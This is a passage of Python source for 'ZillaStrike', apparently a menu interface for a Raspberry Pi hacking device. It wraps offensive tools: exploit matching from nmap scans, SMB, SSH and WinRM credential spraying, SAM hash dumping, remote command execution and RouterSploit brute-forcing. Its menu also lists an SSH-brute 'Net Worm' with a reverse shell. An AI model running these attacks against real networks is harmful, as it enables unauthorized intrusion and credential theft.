                    'name_array+=("Exploit")\n'
                    'package_array+=("exploitdb")\n'
                    '## Shellcodes\n'
                    'files_array+=("files_shellcodes.csv")\n'
                    'path_array+=("/opt/exploit-database")\n'
                    'name_array+=("Shellcode")\n'
                    'package_array+=("exploitdb")\n'
                )
                subprocess.run(f"cat << 'RCEOF' | sudo tee {rc_file} >/dev/null\n{rc_fix}RCEOF",
                               shell=True, timeout=10)
                home_rc = os.path.expanduser("~/.searchsploit_rc")
                try:
                    with open(home_rc, "w") as f:
                        f.write(rc_fix)
                except: pass
        except: pass

        if action == "keyword":
            term = get_input(stdscr, "Search term (e.g. apache 2.4)")
            if not term: continue
            run_cmd(stdscr, f"searchsploit {term}", "exploitdb", term.replace(" ", "_"), 60)

        elif action == "cve":
            cve = get_input(stdscr, "CVE ID (e.g. 2021-44228)")
            if not cve: continue
            run_cmd(stdscr, f"searchsploit --cve {cve}", "exploitdb", f"cve_{cve}", 60)

        elif action == "nmap":
            # Look for recent nmap XML output or ask for target
            nmap_files = []
            nmap_dir = f"{LOOT_DIR}/nmap"
            if os.path.isdir(nmap_dir):
                for f in sorted(os.listdir(nmap_dir), reverse=True)[:20]:
                    if f.endswith(".xml"):
                        nmap_files.append((f, os.path.join(nmap_dir, f)))
            if nmap_files:
                items = [(f, p) for f, p in nmap_files]
                items.append(("Run New Nmap Scan", "new"))
                choice = pick_list(stdscr, "Select Nmap XML", items)
                if not choice: continue
                if choice == "new":
                    target = get_input(stdscr, "Target IP/host")
                    if not target: continue
                    add_history(HISTORY, "targets", target)
                    xml_out = loot_path("nmap", f"sV_{target}").replace(".txt", ".xml")
                    run_cmd(stdscr, f"nmap -sV -oX {xml_out} {target}", "nmap", f"sV_{target}", 300)
                    if os.path.isfile(xml_out):
                        run_cmd(stdscr, f"searchsploit --nmap {xml_out}", "exploitdb", f"match_{target}", 120)
                else:
                    run_cmd(stdscr, f"searchsploit --nmap {choice}", "exploitdb", f"match_{os.path.basename(choice)}", 120)
            else:
                target = get_input(stdscr, "Target IP/host")
                if not target: continue
                add_history(HISTORY, "targets", target)
                xml_out = loot_path("nmap", f"sV_{target}").replace(".txt", ".xml")
                curses.endwin()
                print(f"\n\033[1;31m[ZillaStrike]\033[0m Running nmap -sV then auto-matching exploits...")
                sys.stdout.flush()
                try:
                    subprocess.run(f"nmap -sV -oX {xml_out} {target} 2>&1 | tee {loot_path('nmap', f'sV_{target}')}",
                                   shell=True, timeout=300)
                except subprocess.TimeoutExpired: pass
                except KeyboardInterrupt: pass
                if os.path.isfile(xml_out):
                    print(f"\n\033[1;32m[+] Matching exploits...\033[0m\n")
                    outfile = loot_path("exploitdb", f"match_{target}")
                    try:
                        subprocess.run(f"searchsploit --nmap {xml_out} 2>&1 | tee {outfile}",
                                       shell=True, timeout=120)
                    except: pass
                else:
                    print(f"\033[1;31m[!] No XML output from nmap\033[0m")
                print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
                wait_key()
                stdscr.refresh(); curses.doupdate()

        elif action == "update":
            run_cmd_quick(stdscr, "sudo searchsploit -u")

# ── NetExec (CrackMapExec successor) ─────────────────
def netexec_menu(stdscr):
    """NetExec — network auth spray + lateral movement."""
    global HISTORY

    def nxc_installed():
        for cmd in ["nxc", "netexec", "crackmapexec"]:
            try:
                r = subprocess.run(f"which {cmd} 2>/dev/null", shell=True,
                                   capture_output=True, text=True, timeout=5)
                if r.returncode == 0 and r.stdout.strip():
                    return r.stdout.strip()
            except: pass
        # Check snap path directly (not in PATH until reboot)
        if os.path.isfile("/snap/bin/crackmapexec"):
            return "/snap/bin/crackmapexec"
        return None

    def install_nxc(stdscr):
        curses.endwin()
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Installing CrackMapExec via snap...")
        print(f"\033[1;33m[NetExec can't compile on Pi Zero — using CrackMapExec]\033[0m")
        try:
            # Install snapd if needed
            print(f"\033[1;34m[*] Installing snapd...\033[0m")
            subprocess.run("sudo apt-get install -y snapd 2>&1 | tail -5",
                           shell=True, timeout=120)
            # snapd needs a reboot on first install, but try anyway
            subprocess.run("sudo systemctl enable --now snapd.socket 2>&1",
                           shell=True, timeout=15)
            subprocess.run("sudo snap install snapd 2>&1 | tail -3",
                           shell=True, timeout=120)
            # Install CrackMapExec
            print(f"\033[1;34m[*] snap install crackmapexec...\033[0m")
            r = subprocess.run("sudo snap install crackmapexec 2>&1 | tail -5",
                           shell=True, timeout=180)
            # Add snap bin to PATH for current session
            if "/snap/bin" not in os.environ.get("PATH", ""):
                os.environ["PATH"] = os.environ.get("PATH", "") + ":/snap/bin"
            if nxc_installed():
                print(f"\033[1;32m[+] CrackMapExec installed!\033[0m")
            else:
                print(f"\033[1;33m[!] May need a reboot first — try:\033[0m")
                print(f"\033[1;33m    sudo reboot\033[0m")
                print(f"\033[1;33m    Then re-run install from menu\033[0m")
        except subprocess.TimeoutExpired:
            print(f"\033[1;31m[!] Timed out\033[0m")
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    nxc_bin = nxc_installed()
    nxc_ok = "✓" if nxc_bin else "✗"
    nxc_cmd = os.path.basename(nxc_bin) if nxc_bin else "nxc"

    while True:
        action = pick_list(stdscr, "NetExec", [
            ("SMB Spray (password)", "smb_pass"),
            ("SMB Spray (hash)", "smb_hash"),
            ("SMB Enum Shares", "smb_shares"),
            ("SSH Spray", "ssh"),
            ("WinRM Spray", "winrm"),
            ("SAM Dump (needs admin)", "sam"),
            ("Command Exec", "exec"),
            (f"Install CrackMapExec [{nxc_ok}]", "install"),
        ])
        if not action: return

        if action == "install":
            install_nxc(stdscr)
            nxc_bin = nxc_installed()
            nxc_ok = "✓" if nxc_bin else "✗"
            nxc_cmd = os.path.basename(nxc_bin) if nxc_bin else "nxc"
            continue

        if not nxc_installed():
            show_msg(stdscr, "NetExec not installed!", 7)
            continue

        if action == "smb_pass":
            target = get_input(stdscr, "Target IP/subnet")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            pw = get_input(stdscr, "Password")
            if not pw: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} smb {target} -u '{user}' -p '{pw}'",
                    "netexec", f"smb_{target}", 300)

        elif action == "smb_hash":
            target = get_input(stdscr, "Target IP/subnet")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            nthash = get_input(stdscr, "NTLM hash")
            if not nthash: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} smb {target} -u '{user}' -H '{nthash}'",
                    "netexec", f"smb_hash_{target}", 300)

        elif action == "smb_shares":
            target = get_input(stdscr, "Target IP/subnet")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            pw = get_input(stdscr, "Password")
            if not pw: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} smb {target} -u '{user}' -p '{pw}' --shares",
                    "netexec", f"shares_{target}", 300)

        elif action == "ssh":
            target = get_input(stdscr, "Target IP/subnet")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            pw = get_input(stdscr, "Password")
            if not pw: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} ssh {target} -u '{user}' -p '{pw}'",
                    "netexec", f"ssh_{target}", 300)

        elif action == "winrm":
            target = get_input(stdscr, "Target IP/subnet")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            pw = get_input(stdscr, "Password")
            if not pw: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} winrm {target} -u '{user}' -p '{pw}'",
                    "netexec", f"winrm_{target}", 300)

        elif action == "sam":
            target = get_input(stdscr, "Target IP (admin access)")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            pw = get_input(stdscr, "Password")
            if not pw: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} smb {target} -u '{user}' -p '{pw}' --sam",
                    "netexec", f"sam_{target}", 300)

        elif action == "exec":
            target = get_input(stdscr, "Target IP")
            if not target: continue
            user = get_input(stdscr, "Username")
            if not user: continue
            pw = get_input(stdscr, "Password")
            if not pw: continue
            cmd = get_input(stdscr, "Command to run")
            if not cmd: continue
            add_history(HISTORY, "targets", target)
            run_cmd(stdscr, f"{nxc_cmd} smb {target} -u '{user}' -p '{pw}' -x '{cmd}'",
                    "netexec", f"exec_{target}", 300)

# ── RouterSploit ──────────────────────────────────────
def routersploit_menu(stdscr):
    """RouterSploit — exploit routers, cameras, IoT devices."""
    global HISTORY

    RSF_DIR = "/opt/routersploit"

    def rsf_installed():
        if os.path.isfile(f"{RSF_DIR}/rsf.py"):
            return f"{RSF_DIR}/rsf.py"
        try:
            r = subprocess.run("which rsf.py 2>/dev/null", shell=True,
                               capture_output=True, text=True, timeout=5)
            if r.returncode == 0 and r.stdout.strip():
                return r.stdout.strip()
        except: pass
        # Also check pip install
        try:
            r = subprocess.run("python3 -c 'import routersploit' 2>/dev/null", shell=True,
                               capture_output=True, text=True, timeout=5)
            if r.returncode == 0:
                return "routersploit"
        except: pass
        return None

    def install_rsf(stdscr):
        curses.endwin()
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Installing RouterSploit...")
        try:
            if not os.path.isdir(RSF_DIR):
                print(f"\033[1;34m[*] Cloning repository...\033[0m")
                r = subprocess.run(
                    ["sudo", "git", "clone", "https://github.com/threat9/routersploit", RSF_DIR],
                    capture_output=True, text=True, timeout=180)
                if r.returncode != 0:
                    print(f"\033[1;31m[!] Clone failed: {r.stderr[:100]}\033[0m")
                    wait_key(); stdscr.refresh(); curses.doupdate(); return
            print(f"\033[1;34m[*] Installing requirements...\033[0m")
            subprocess.run(
                f"cd {RSF_DIR} && sudo python3 -m pip install -r requirements.txt --break-system-packages 2>&1 | tail -10",
                shell=True, timeout=600)
            # Install commonly missing deps explicitly
            print(f"\033[1;34m[*] Installing extra deps (telnetlib3, etc)...\033[0m")
            subprocess.run(
                "sudo python3 -m pip install telnetlib3 future requests paramiko pysnmp pycryptodome --break-system-packages 2>&1 | tail -5",
                shell=True, timeout=120)
            if os.path.isfile(f"{RSF_DIR}/rsf.py"):
                print(f"\033[1;32m[+] RouterSploit installed!\033[0m")
            else:
                print(f"\033[1;31m[!] Install may have failed\033[0m")
        except subprocess.TimeoutExpired:
            print(f"\033[1;31m[!] Timed out\033[0m")
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    rsf_ok = "✓" if rsf_installed() else "✗"

    while True:
        action = pick_list(stdscr, "RouterSploit", [
            ("AutoPwn Scan", "autopwn"),
            ("Scan Target", "scan"),
            ("Brute Force Creds", "creds"),
            ("Interactive Shell", "shell"),
            (f"Install RouterSploit [{rsf_ok}]", "install"),
        ])
        if not action: return

        if action == "install":
            install_rsf(stdscr)
            rsf_ok = "✓" if rsf_installed() else "✗"
            continue

        rsf = rsf_installed()
        if not rsf:
            show_msg(stdscr, "RouterSploit not installed!", 7)
            continue

        rsf_run = f"python3 {RSF_DIR}/rsf.py" if os.path.isfile(f"{RSF_DIR}/rsf.py") else "python3 -m routersploit"

        if action == "autopwn":
            target = get_input(stdscr, "Target IP")
            if not target: continue
            add_history(HISTORY, "targets", target)
            outfile = loot_path("routersploit", f"autopwn_{target}")
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m AutoPwn scanning {target}...")
            print(f"\033[1;33m[Checks all exploits — this takes a while]\033[0m")
            print(f"\033[1;33m[Ctrl+C to stop]\033[0m\n")
            sys.stdout.flush()
            # Run autopwn via script PTY wrapper
            rsf_cmds = f"use scanners/autopwn\\nset target {target}\\nrun\\nexit\\n"
            cmd = f"script -qc \"echo -e '{rsf_cmds}' | {rsf_run}\" {outfile}"
            try: subprocess.run(cmd, shell=True, timeout=600)
            except subprocess.TimeoutExpired: print(f"\n\033[1;33m[Timeout 10min]\033[0m")
            except KeyboardInterrupt: print(f"\n\033[1;33m[Stopped]\033[0m")
            try:
                if os.path.getsize(outfile) == 0: os.remove(outfile)
            except: pass
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
            wait_key()
            stdscr.refresh(); curses.doupdate()

        elif action == "scan":
            target = get_input(stdscr, "Target IP")
            if not target: continue
            add_history(HISTORY, "targets", target)
            # Let user pick scanner type
            stype = pick_list(stdscr, "Scanner Type", [
                ("All Vulnerabilities", "scanners/autopwn"),
                ("Router-Specific", "scanners/routers/router_scan"),
                ("Camera-Specific", "scanners/cameras/camera_scan"),
                ("Misc Devices", "scanners/misc/misc_scan"),
            ])
            if not stype: continue
            outfile = loot_path("routersploit", f"scan_{target}")
            rsf_cmds = f"use {stype}\\nset target {target}\\nrun\\nexit\\n"
            cmd = f"script -qc \"echo -e '{rsf_cmds}' | {rsf_run}\" {outfile}"
            run_cmd(stdscr, cmd, "routersploit", f"scan_{target}", 600)

        elif action == "creds":
            target = get_input(stdscr, "Target IP")
            if not target: continue
            add_history(HISTORY, "targets", target)
            svc = pick_list(stdscr, "Service to Brute", [
                ("HTTP Basic", "creds/http_basic_bruteforce"),
                ("HTTP Form", "creds/http_form_bruteforce"),
                ("SSH", "creds/ssh_bruteforce"),
                ("Telnet", "creds/telnet_bruteforce"),
                ("FTP", "creds/ftp_bruteforce"),
                ("SNMP", "creds/snmp_bruteforce"),
            ])
            if not svc: continue
            outfile = loot_path("routersploit", f"creds_{target}")
            rsf_cmds = f"use {svc}\\nset target {target}\\nrun\\nexit\\n"
            cmd = f"script -qc \"echo -e '{rsf_cmds}' | {rsf_run}\" {outfile}"
            run_cmd(stdscr, cmd, "routersploit", f"creds_{target}", 600)

        elif action == "shell":
            # Drop into interactive RouterSploit
            curses.endwin()
            print(f"\n\033[1;31m[ZillaStrike]\033[0m Launching RouterSploit shell...")
            print(f"\033[1;33m[Type 'exit' to return to ZillaStrike]\033[0m\n")
            try: subprocess.run(rsf_run, shell=True)
            except KeyboardInterrupt: pass
            stdscr.refresh(); curses.doupdate()

# ── Main Menu ──────────────────────────────────────────
MAIN_MENU = [
    # ─── ATTACK ───
    {"cat": "ATTACK"},
    {"name": "WiFi Attack",   "icon": "⚡", "desc": "Guided WiFi hacking",    "fn": wifi_wizard},
    {"name": "Net Worm",      "icon": "☣", "desc": "SSH brute + rev shell",  "fn": networm_menu},
    {"name": "SMB Spy",       "icon": "⌬", "desc": "SMB host discovery",    "fn": smbspy_menu},
    {"name": "Net Hunter",    "icon": "◎", "desc": "Enum + cred spray",     "fn": nethunter_menu},
    {"name": "Responder",     "icon": "☇", "desc": "LLMNR/NBT-NS poisoner",  "fn": responder_menu},
    {"name": "Impacket",      "icon": "⛓", "desc": "Post-exploit/relay",     "fn": impacket_menu},
    {"name": "NetExec",       "icon": "⚔", "desc": "Cred spray/lateral",     "fn": netexec_menu},
    {"name": "RouterSploit",  "icon": "⌁", "desc": "Router/IoT exploit",     "fn": routersploit_menu},
    # ─── RECON ───
    {"cat": "RECON"},
    {"name": "WiFi Radar",   "icon": "◉", "desc": "CSI presence detect",  "fn": radar_menu},
    {"name": "BLE Scan",      "icon": "☰", "desc": "Bluetooth LE recon",     "fn": ble_menu},
    {"name": "Nmap",          "icon": "⌖", "desc": "Network scanner",        "fn": nmap_menu},
    {"name": "ZillaScan",     "icon": "☢", "desc": "Recon toolkit",          "fn": zillascan_menu},
    {"name": "Web Recon",     "icon": "☄", "desc": "subfinder/httpx/gau",    "fn": webrecon_menu},
    {"name": "Vuln Scan",     "icon": "☠", "desc": "nuclei",                 "fn": vulnscan_menu},
    {"name": "Fuzzing",       "icon": "⚒", "desc": "ffuf/gobuster",          "fn": fuzz_menu},
    {"name": "BloodHound",   "icon": "♛", "desc": "Attack path mapping",    "fn": bloodhound_menu},
    {"name": "ExploitDB",    "icon": "⚑", "desc": "Exploit search/match",   "fn": exploitdb_menu},
    # ─── TOOLS ───
    {"cat": "TOOLS"},
    {"name": "Network",       "icon": "☷", "desc": "Utils & info",           "fn": network_menu},
    {"name": "Files",         "icon": "⌂", "desc": "Browse files",           "fn": lambda s: file_browser(s)},
    {"name": "Loot",          "icon": "♠", "desc": "Saved scan results",     "fn": loot_browser},
    {"name": "Terminal",      "icon": "█", "desc": "Drop to bash shell",     "fn": drop_terminal},
    {"name": "Web Transfer",  "icon": "↑", "desc": "Phone/laptop file xfer", "fn": web_transfer_menu},
    {"name": "Settings",      "icon": "⚙", "desc": "System config",          "fn": settings_menu},
]

def first_boot_setup(stdscr):
    """First-boot password setup — runs once after fresh flash."""
    if os.path.exists(FIRSTBOOT_FLAG):
        return  # already set up
    h, w = stdscr.getmaxyx()
    # --- Welcome screen ---
    stdscr.clear()
    banner = [
        "╔════════════════════════════════╗",
        "║     Welcome to ZillaOS!        ║",
        "║   First-Time Setup Required    ║",
        "╚════════════════════════════════╝",
    ]
    sy = max(0, h // 2 - len(banner) - 2)
    for i, line in enumerate(banner):
        sx = max(0, (w - len(line)) // 2)
        try: stdscr.addnstr(sy+i, sx, line, w-sx, curses.color_pair(4)|curses.A_BOLD)
        except curses.error: pass
    msg = "Press ENTER to begin setup"
    try: stdscr.addnstr(sy + len(banner) + 1, max(0, (w - len(msg))//2), msg, w, curses.color_pair(3))
    except curses.error: pass
    stdscr.refresh()
    # Wait for ENTER
    while True:
        k = stdscr.getch()
        if k in (curses.KEY_ENTER, 10, 13): break

    # --- Password setup ---
    while True:
        stdscr.clear()
        draw_header(stdscr, w)
        try: stdscr.addnstr(2, 1, "── Set Password for 'pi' user ──", w-2, curses.color_pair(4)|curses.A_BOLD)
        except curses.error: pass
        try: stdscr.addnstr(4, 1, "New password: ", w-2, curses.color_pair(3))
        except curses.error: pass
        stdscr.refresh()
        # Hidden password input
        curses.curs_set(0)
        pw1 = _get_password(stdscr, 4, 15, w)
        if not pw1:
            show_msg(stdscr, "Password cannot be empty!", 7)
            continue
        try: stdscr.addnstr(6, 1, "Confirm password: ", w-2, curses.color_pair(3))
        except curses.error: pass
        stdscr.refresh()
        pw2 = _get_password(stdscr, 6, 19, w)
        curses.curs_set(0)
        if pw1 != pw2:
            show_msg(stdscr, "Passwords don't match! Try again.", 7)
            continue
        # Set the password via chpasswd
        try:
            proc = subprocess.run(
                ["chpasswd"], input=f"pi:{pw1}\n",
                capture_output=True, text=True, timeout=5
            )
            if proc.returncode != 0:
                show_msg(stdscr, f"Error: {proc.stderr.strip()}", 7)
                continue
        except Exception as e:
            show_msg(stdscr, f"Failed: {e}", 7)
            continue
        break  # success

    # --- Optional hostname ---
    stdscr.clear()
    draw_header(stdscr, w)
    try: stdscr.addnstr(2, 1, "── Hostname Setup ──", w-2, curses.color_pair(4)|curses.A_BOLD)
    except curses.error: pass
    current_host = socket.gethostname()
    try: stdscr.addnstr(4, 1, f"Current hostname: {current_host}", w-2, curses.color_pair(3))
    except curses.error: pass
    try: stdscr.addnstr(6, 1, "New hostname (ENTER to keep):", w-2, curses.color_pair(3))
    except curses.error: pass
    stdscr.refresh()
    new_host = get_input(stdscr, "", default="", y=7, x=1)
    if new_host and new_host != current_host:
        try:
            subprocess.run(["hostnamectl", "set-hostname", new_host], timeout=5)
            # Update /etc/hosts too
            with open("/etc/hosts", "r") as f: hosts = f.read()
            hosts = hosts.replace(current_host, new_host)
            with open("/etc/hosts", "w") as f: f.write(hosts)
        except Exception:
            pass

    # --- Create flag file so this never runs again ---
    try:
        with open(FIRSTBOOT_FLAG, "w") as f:
            f.write(f"Setup completed {time.strftime('%Y-%m-%d %H:%M')}\n")
    except Exception:
        pass

    # --- Done ---
    stdscr.clear()
    done_msg = "Setup complete! Launching ZillaStrike..."
    try: stdscr.addnstr(h//2, max(0,(w-len(done_msg))//2), done_msg, w, curses.color_pair(4)|curses.A_BOLD)
    except curses.error: pass
    stdscr.refresh(); time.sleep(2)


def _get_password(stdscr, y, x, w):
    """Read password input showing asterisks."""
    buf = ""
    max_field = w - x - 2
    while True:
        # Show asterisks
        vis = "*" * min(len(buf), max_field)
        try:
            stdscr.move(y, x)
            stdscr.clrtoeol()
            stdscr.addnstr(y, x, vis, max_field, curses.color_pair(6))
        except curses.error: pass
        try: stdscr.move(y, x + min(len(buf), max_field))
        except curses.error: pass
        stdscr.refresh()
        k = stdscr.getch()
        if k in (curses.KEY_ENTER, 10, 13):
            return buf
        elif k == 27:  # ESC
            return ""
        elif k in (curses.KEY_BACKSPACE, 127, 8):
            if buf: buf = buf[:-1]
        elif 32 <= k <= 126:
            buf += chr(k)
    return buf


def draw_splash(stdscr):
    stdscr.clear(); h, w = stdscr.getmaxyx(); init_colors()
    splash = [
        "╔══════════════════════════════════════╗",
        "║ ███████╗██╗██╗     ██╗      █████╗  ║",
        "║ ╚══███╔╝██║██║     ██║     ██╔══██╗ ║",
        "║   ███╔╝ ██║██║     ██║     ███████║ ║",
        "║  ███╔╝  ██║██║     ██║     ██╔══██║ ║",
        "║ ███████╗██║███████╗███████╗██║  ██║ ║",
        "║ ╚══════╝╚═╝╚══════╝╚══════╝╚═╝  ╚═╝║",
        "║            ██████  ███████           ║",
        "║           ██    ██ ██                ║",
        "║           ██    ██ ███████           ║",
        "║           ██    ██      ██           ║",
        "║            ██████  ███████           ║",
        "║                                      ║",
        "║        ── HACKAZILLAREX ──           ║",
        "║      Hunt. Hack. Dominate.           ║",
        "╚══════════════════════════════════════╝",
    ]
    sy = max(0, (h - len(splash)) // 2)
    for i, line in enumerate(splash):
        if sy + i >= h: break
        sx = max(0, (w - len(line)) // 2)
        try: stdscr.addnstr(sy+i, sx, line, w-sx, curses.color_pair(4)|curses.A_BOLD)
        except curses.error: pass
    stdscr.refresh(); time.sleep(2)

def _menu_items():
    """Return only selectable items (skip category headers)."""
    return [m for m in MAIN_MENU if "fn" in m]

def _menu_rows():
    """Build display rows: (type, item) — type is 'cat' or 'item'."""
    rows = []
    for m in MAIN_MENU:
        if "cat" in m:
            rows.append(("cat", m))
        else:
            rows.append(("item", m))
    return rows

def draw_main(stdscr, sel):
    stdscr.clear(); h, w = stdscr.getmaxyx(); draw_header(stdscr, w)
    rows = _menu_rows()
    items = _menu_items()
    # Map selected item index to row index for scrolling
    sel_item = items[sel]
    sel_row = next(i for i, (t, m) in enumerate(rows) if m is sel_item)
    vis = h - 4
    start = max(0, sel_row - vis + 1)
    # Don't start on a category header if we can avoid it
    if start > 0 and rows[start][0] == "cat" and start > 0:
        start = max(0, start - 1)
    y = 2
    for idx in range(start, len(rows)):
        if y >= h - 1: break
        rtype, m = rows[idx]
        if rtype == "cat":
            # Category banner — dim separator line
            label = f" {m['cat']} "
            pad = w - len(label) - 2
            banner = f"─{label}" + "─" * max(0, pad)
            try: stdscr.addnstr(y, 0, banner[:w], w, curses.color_pair(7)|curses.A_DIM)
            except curses.error: pass
        else:
            icon = m.get("icon", " ")
            if m is sel_item:
                line = f" ▶ {icon} {m['name']:<12}{m['desc']}"
                try: stdscr.addnstr(y, 0, line.ljust(w)[:w], w, curses.color_pair(2)|curses.A_BOLD)
                except curses.error: pass
            else:
                try:
                    stdscr.addnstr(y, 1, f"{icon} ", w-1, curses.color_pair(7))
                    stdscr.addnstr(y, 4, m['name'], curses.color_pair(4)|curses.A_BOLD)
                    stdscr.addnstr(y, 17, m['desc'], curses.color_pair(3))
                except curses.error: pass
        y += 1
    draw_footer(stdscr, h, w); stdscr.refresh()

def _startup_update_check(stdscr):
    """Check OTA on boot — show popup if update available."""
    try:
        h, w = stdscr.getmaxyx()
        stdscr.clear()
        draw_header(stdscr, w)
        stdscr.addstr(2, 2, "Checking for updates...", curses.color_pair(3))
        stdscr.refresh()
        info = ota_check()
        if not info or not info.get("zs_avail"):
            return  # no update or check failed — silent
        rv = info["zs_remote"]
        # Draw centered popup box
        stdscr.clear()
        draw_header(stdscr, w)
        bw = min(w - 4, 30)  # box width
        bx = max(0, (w - bw) // 2)
        by = 2
        lines = [
            f"{'⬆ Update Available!':^{bw-2}}",
            f"{'':^{bw-2}}",
            f"{'v' + rv + ' ready':^{bw-2}}",
            f"{'':^{bw-2}}",
            f"{'C=Update  Z=Skip':^{bw-2}}",
        ]
        # Top border
        try: stdscr.addstr(by, bx, "┌" + "─"*(bw-2) + "┐", curses.color_pair(4)|curses.A_BOLD)
        except curses.error: pass
        for i, ln in enumerate(lines):
            try: stdscr.addstr(by+1+i, bx, "│" + ln[:bw-2].ljust(bw-2) + "│", curses.color_pair(4)|curses.A_BOLD)
            except curses.error: pass
        # Bottom border
        try: stdscr.addstr(by+len(lines)+1, bx, "└" + "─"*(bw-2) + "┘", curses.color_pair(4)|curses.A_BOLD)
        except curses.error: pass
        stdscr.refresh()
        # Wait for keypress
        k = stdscr.getch()
        if k in (ord('c'), ord('C'), curses.KEY_ENTER, 10, 13):
            ota_apply_zs(stdscr)
    except:
        pass  # never block boot on update check failure

def main(stdscr):
    curses.curs_set(0); init_colors(); ensure_loot()
    first_boot_setup(stdscr)
    _startup_update_check(stdscr)
    sel = 0
    items = _menu_items()
    while True:
        draw_main(stdscr, sel)
        k = stdscr.getch()
        if k in (curses.KEY_UP, ord('k'), ord('f'), ord('F')): sel = (sel-1) % len(items)
        elif k in (curses.KEY_DOWN, ord('j'), ord('x'), ord('X')): sel = (sel+1) % len(items)
        elif k in (curses.KEY_ENTER, 10, 13, ord('c'), ord('C')):
            items[sel]["fn"](stdscr)
        elif k in (ord('q'), ord('Q')):
            if confirm(stdscr, "Quit ZillaStrike?"): break

if __name__ == "__main__":
    signal.signal(signal.SIGINT, lambda s,f: None)
    # Show logo splash on framebuffer before TUI
    try:
        subprocess.run(["python3", "/usr/local/bin/zillasplash"], timeout=5)
    except: pass
    try: curses.wrapper(main)
    except KeyboardInterrupt: pass
    finally: curses.endwin(); print("\n\033[1;31m[ZillaStrike]\033[0m Session ended.\n")
